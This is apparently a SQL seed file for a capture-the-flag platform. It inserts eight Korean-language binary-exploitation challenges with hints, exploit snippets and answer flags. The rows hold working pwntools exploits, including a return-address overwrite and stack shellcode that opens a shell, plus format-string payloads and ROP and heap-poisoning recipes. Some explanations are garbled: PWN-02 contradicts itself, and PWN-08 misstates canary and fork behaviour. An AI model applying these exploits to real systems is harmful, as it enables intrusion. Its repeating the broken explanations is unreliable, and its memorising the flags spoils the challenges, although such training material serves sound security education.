SET client_encoding = 'UTF8';

INSERT INTO challenges (title, description, category, points, flag, is_visible, author_id, min_points, decay_per_minute) VALUES

(
  '[PWN-01] 스택의 비밀',
  E'## 난이도: Easy\n\n로컬 서비스에서 사용자 이름을 입력받는 간단한 프로그램입니다.\n개발자가 실수로 버퍼 크기를 잘못 설정했습니다.\n\n```\nnc pwn.kyctf.local 9001\n```\n\n### 바이너리 보호기법\n- Arch: amd64-64-little\n- RELRO: Partial RELRO\n- Stack Canary: 없음\n- NX: Enabled\n- PIE: 없음 (주소 고정)\n\n### 설명\n프로그램은 이름을 입력받아 "Hello, {name}!" 을 출력합니다.\n`gets()` 함수를 사용하고 있으며, 입력 길이를 전혀 검사하지 않습니다.\n바이너리 안에 `win()` 이라는 함수가 존재하며, 이 함수가 호출되면 플래그를 출력합니다.\n\n### 핵심 취약점\n- `gets(buf)` — 입력 길이 무제한 → 스택 버퍼 오버플로우\n- 카나리 없음 → 리턴 주소 직접 덮어쓰기 가능\n\n### 풀이 방향\n1. `gdb` 또는 `objdump -d`로 `win()` 함수 주소를 확인하세요.\n2. `cyclic` 패턴으로 buf 오프셋(72바이트)을 찾으세요.\n3. `p64(win_addr)` 로 리턴 주소를 덮어쓰세요.\n\n**예시 익스 코드 (pwntools)**\n```python\nfrom pwn import *\np = remote(''pwn.kyctf.local'', 9001)\nwin = 0x401196  # objdump로 확인\npayload = b''A'' * 72 + p64(win)\np.sendlineafter(b''name: '', payload)\nprint(p.recvall())\n```',
  'pwn', 100,
  'FLAG{g3ts_1s_d4ng3r0us_buff3r_0v3rfl0w_101}',
  true, 137, 0, 0
),

(
  '[PWN-02] 포맷 스트링 아티스트',
  E'## 난이도: Easy\n\n사용자가 입력한 문자열을 `printf()` 의 첫 번째 인자로 직접 넘겨주는 프로그램입니다.\n\n```\nnc pwn.kyctf.local 9002\n```\n\n### 바이너리 보호기법\n- Arch: amd64-64-little\n- RELRO: Partial RELRO\n- Stack Canary: Enabled\n- NX: Enabled\n- PIE: 없음\n\n### 설명\n프로그램 내부에서 플래그를 스택 변수에 저장한 뒤 `printf(user_input)` 를 호출합니다.\n포맷 스트링 취약점을 이용해 스택 메모리를 읽어내면 플래그를 획득할 수 있습니다.\n\n### 핵심 취약점\n- `printf(buf)` 대신 `printf(buf)` 형태로 포맷 스트링을 직접 사용\n- `%p`, `%s`, `%n$s` 형식으로 스택 임의 위치를 읽을 수 있음\n\n### 풀이 방향\n1. `%p.%p.%p.%p.%p.%p.%p.%p` 를 입력해 스택 값을 확인하세요.\n2. 출력된 값 중 ASCII 범위에 해당하는 값을 찾으세요 (플래그 일부).\n3. `%{offset}$s` 형식으로 특정 위치의 문자열을 직접 읽어내세요.\n4. 오프셋은 보통 6~12 사이입니다. 직접 브루트포스해보세요.\n\n**예시**\n```\n입력: %6$p.%7$p.%8$p.%9$p\n출력: 0x47414c46.0x7b747... ← ''FLAG{'' 가 보임\n```',
  'pwn', 150,
  'FLAG{printf_f0rm4t_str1ng_l34k5_3v3ryth1ng}',
  true, 137, 0, 0
),

(
  '[PWN-03] 셸코드 주입',
  E'## 난이도: Easy\n\n이 서버는 사용자가 제공한 데이터를 스택에 저장하고, 버퍼 주소로 점프합니다.\nNX(No-Execute)가 꺼져 있어 스택이 실행 가능합니다.\n\n```\nnc pwn.kyctf.local 9003\n```\n\n### 바이너리 보호기법\n- Arch: amd64-64-little\n- RELRO: Partial RELRO\n- Stack Canary: 없음\n- NX: **Disabled** ← 핵심!\n- PIE: 없음\n\n### 설명\n`mmap()` 없이도 스택이 실행 가능한 상태입니다.\n`read(0, buf, 256)` 으로 최대 256바이트를 받은 뒤 리턴합니다.\n바이너리가 buf 주소를 직접 출력해주므로 주소 릭이 필요 없습니다.\n\n### 핵심 취약점\n- NX 비활성화 → 스택에 올린 코드를 직접 실행 가능\n- buf 주소 출력 → 주소 예측 불필요\n\n### 풀이 방향\n1. pwntools `shellcraft.amd64.linux.sh()` 로 쉘코드 생성\n2. 출력된 buf 주소를 파싱해서 리턴 주소로 사용\n3. payload = shellcode + padding + p64(buf_addr)\n\n**예시 익스 코드**\n```python\nfrom pwn import *\ncontext.arch = ''amd64''\np = remote(''pwn.kyctf.local'', 9003)\nbuf_addr = int(p.recvline().split()[-1], 16)\nsc = asm(shellcraft.sh())\npayload = sc.ljust(72, b''\\x90'') + p64(buf_addr)\np.send(payload)\np.interactive()\n```',
  'pwn', 200,
  'FLAG{sh3llc0d3_1nj3ct10n_nx_d1s4bl3d_pwn3d}',
  true, 137, 0, 0
),

(
  '[PWN-04] 라이브러리의 함정',
  E'## 난이도: Medium\n\nNX가 활성화되어 있어 직접 셸코드 주입은 안 됩니다.\n하지만 libc 안에는 이미 쓸 수 있는 함수들이 있습니다...\n\n```\nnc pwn.kyctf.local 9004\n```\n\n### 바이너리 보호기법\n- Arch: amd64-64-little\n- RELRO: Partial RELRO\n- Stack Canary: 없음\n- NX: Enabled\n- PIE: 없음\n- libc 버전: Ubuntu GLIBC 2.31-13\n\n### 설명\n`read()` 로 큰 입력을 받아 버퍼 오버플로우가 발생합니다.\nGOT(Global Offset Table)를 통해 libc 함수 주소를 릭한 뒤,\n`system(\"/bin/sh\")` 를 호출하는 ret2libc 기법을 사용하세요.\n\n### 핵심 기술: ret2libc\n1. `pop rdi; ret` 가젯으로 인자를 설정\n2. `puts(puts@GOT)` 호출로 libc 주소 릭\n3. 릭된 주소 - puts offset = libc base\n4. libc base + system offset = system 주소\n5. `system(\"/bin/sh\")` 호출\n\n### 가젯 찾기\n```bash\nROPgadget --binary ./chall | grep "pop rdi"\n# 예: 0x401293 : pop rdi ; ret\n```\n\n**스택 레이아웃 (오프셋 40바이트)**\n`[40바이트 패딩][pop rdi; ret][puts@GOT 주소][puts@PLT][main 재호출][pop rdi; ret][/bin/sh 주소][system]`',
  'pwn', 300,
  'FLAG{r3t2l1bc_g0t_l34k_4nd_syst3m_sh3ll}',
  true, 137, 0, 0
),

(
  '[PWN-05] 카나리를 넘어서',
  E'## 난이도: Medium\n\n스택 카나리가 활성화되어 있습니다.\n무작정 오버플로우하면 `__stack_chk_fail` 이 호출되며 프로세스가 종료됩니다.\n그러나 프로그램의 다른 기능이 카나리를 노출시킵니다.\n\n```\nnc pwn.kyctf.local 9005\n```\n\n### 바이너리 보호기법\n- Arch: amd64-64-little\n- RELRO: Partial RELRO\n- Stack Canary: **Enabled**\n- NX: Enabled\n- PIE: 없음\n\n### 프로그램 흐름\n1. 이름 입력 (포맷 스트링 취약점 존재)\n2. 이름 출력 (`printf(name)` — 취약!)\n3. 메시지 입력 (BOF 취약점 존재)\n\n### 공격 시나리오\n**Step 1 — 카나리 릭**\n- 이름 입력에서 `%{n}$p` 로 스택을 스캔\n- 카나리는 항상 마지막 바이트가 `\\x00` 인 8바이트 값\n- 보통 오프셋 17 ~ 23 사이에 위치\n\n**Step 2 — BOF + 카나리 보존**\n- 스택 레이아웃: `[64바이트 buf][카나리(8)][rbp(8)][리턴 주소(8)]`\n- payload = `A*64` + `p64(canary)` + `p64(0)` + `p64(win_addr)`\n\n### 팁\n```python\n# 카나리 찾기 스크립트\nfor i in range(6, 30):\n    p.sendline(f''%{i}$p''.encode())\n    leak = p.recvline()\n    if b''0x'' in leak and leak.strip().endswith(b''00''):\n        print(f''canary at offset {i}: {leak}'')\n        break\n```',
  'pwn', 400,
  'FLAG{c4n4ry_l34k_v14_f0rm4t_str1ng_byp4ss}',
  true, 137, 0, 0
),

(
  '[PWN-06] ROP 체인 장인',
  E'## 난이도: Hard\n\n셸코드도 안되고, ret2libc 한 번으로도 안됩니다.\n가젯을 직접 조합해 exploit chain을 구성해야 합니다.\n\n```\nnc pwn.kyctf.local 9006\n```\n\n### 바이너리 보호기법\n- Arch: amd64-64-little\n- RELRO: Partial RELRO\n- Stack Canary: 없음\n- NX: Enabled\n- PIE: 없음\n- ASLR: Enabled (libc 주소 랜덤)\n\n### 제약 조건\n- 입력이 한 번만 주어집니다 (ret2main 불가)\n- `system()` / `execve()` 를 직접 호출하는 PLT 없음\n- `/bin/sh` 문자열이 바이너리 내 없음\n\n### 풀이 전략: SROP 또는 syscall ROP\n**방법 A: write syscall로 릭 후 execve**\n1. `pop rax; ret` (rax = 1, syscall number for write)\n2. `pop rdi; ret` (rdi = 1, stdout fd)\n3. `pop rsi; ret` (rsi = write@GOT)\n4. `pop rdx; ret` (rdx = 8)\n5. `syscall` → write@GOT 출력으로 libc 베이스 계산\n6. `execve(\"/bin/sh\", NULL, NULL)` syscall 체인\n\n**필요 가젯 찾기**\n```bash\nROPgadget --binary ./chall --rop --badbytes 0a\nropper -f ./chall --search "pop rax"\n```\n\n**스택 정렬 주의**\ncall 이 아닌 ret 로 함수를 호출할 때 rsp는 16바이트 정렬되어야 합니다.\n`ret` 가젯 하나를 중간에 추가해 정렬하세요.',
  'pwn', 700,
  'FLAG{r0p_ch41n_g4dg3t_m4st3r_3xplo1t3d}',
  true, 137, 0, 0
),

(
  '[PWN-07] 힙의 혼돈',
  E'## 난이도: Hard\n\n메모를 생성/삭제할 수 있는 프로그램입니다.\n`free()` 후 포인터를 NULL로 초기화하지 않는 실수가 있습니다.\n\n```\nnc pwn.kyctf.local 9007\n```\n\n### 바이너리 보호기법\n- Arch: amd64-64-little\n- RELRO: Full RELRO\n- Stack Canary: Enabled\n- NX: Enabled\n- PIE: Enabled\n- glibc: 2.31 (tcache 지원)\n\n### 메뉴\n```\n1. 메모 추가  (malloc)\n2. 메모 읽기  (출력)\n3. 메모 삭제  (free — UAF 취약점!)\n4. 종료\n```\n\n### 취약점: UAF (Use-After-Free)\n`free()` 이후 포인터를 재사용할 수 있어 tcache bin의 fd 포인터를 읽거나 덮어쓸 수 있습니다.\n\n### 공격 시나리오\n**Step 1 — libc 주소 릭**\n- 크기 0x420 이상 청크 2개 할당 후 해제 → unsorted bin에 들어감\n- fd/bk 포인터를 UAF로 읽어 libc 베이스 계산\n\n**Step 2 — tcache poisoning**\n- 크기 0x20 청크 2개 할당 후 해제 → tcache에 들어감\n- UAF로 첫 번째 청크의 fd를 `__free_hook - 0x8` 로 덮어쓰기\n- 두 번 malloc하면 `__free_hook` 위치에 청크가 할당됨\n- `__free_hook` 에 `system` 주소 작성\n\n**Step 3 — 쉘 획득**\n- `\"/bin/sh\\0\"` 가 담긴 청크를 `free()` 하면 `system(\"/bin/sh\")` 호출!',
  'pwn', 800,
  'FLAG{h34p_u4f_tc4ch3_p01s0n1ng_g0t_sh3ll}',
  true, 137, 0, 0
),

(
  '[PWN-08] 절대 방어선 붕괴',
  E'## 난이도: Insane\n\nFull RELRO, Stack Canary, NX, PIE — 현대 바이너리의 모든 보호기법이 활성화되어 있습니다.\n단 하나의 off-by-one 취약점만 존재합니다.\n\n```\nnc pwn.kyctf.local 9008\n```\n\n### 바이너리 보호기법\n- Arch: amd64-64-little\n- RELRO: **Full RELRO**\n- Stack Canary: **Enabled**\n- NX: **Enabled**\n- PIE: **Enabled**\n- glibc: 2.35 (safe-linking 적용)\n\n### 취약점: Off-by-One\n```c\nchar buf[64];\nread(0, buf, 65);  // 1바이트 초과 읽기!\n```\n65번째 바이트가 카나리의 첫 번째 바이트(항상 `\\x00`)를 덮어씁니다.\n`\\x00` 으로만 덮을 수 있으므로 카나리가 `0x????...00` → `0x????...00` 로 같을 때만 통과.\n즉, 카나리의 두 번째 바이트까지 브루트포스하면 1/256 확률로 성공합니다.\n\n### 공격 단계\n**Step 1 — PIE 릭**\n- off-by-one으로 스택 확장 후 saved rip 일부를 읽어냄\n- 하위 12bit은 고정 (ASLR은 페이지 단위 랜덤화)\n- 코드 오프셋을 구해 PIE 베이스 계산\n\n**Step 2 — libc 릭**\n- PIE 베이스를 알면 GOT 주소를 계산 가능\n- ROP 가젯으로 `puts(got)` 호출 → libc 베이스\n\n**Step 3 — One-gadget**\n- `one_gadget libc.so.6` 명령으로 조건부 쉘 획득 가젯 탐색\n- 조건 맞추기 어려우면 `execve(\"/bin/sh\", NULL, NULL)` syscall 직접 구성\n\n**브루트포스 참고**\n- 서버가 fork 기반이면 카나리 값이 프로세스마다 다름 → 평균 256번 시도\n- 서버가 재시작 없이 fork하면 카나리 고정 → 바이트 단위 브루트포스 (최대 8*256 = 2048번)',
  'pwn', 1000,
  'FLAG{0ff_by_0n3_p13_byp4ss_full_r3lr0_pwn3d}',
  true, 137, 0, 0
);
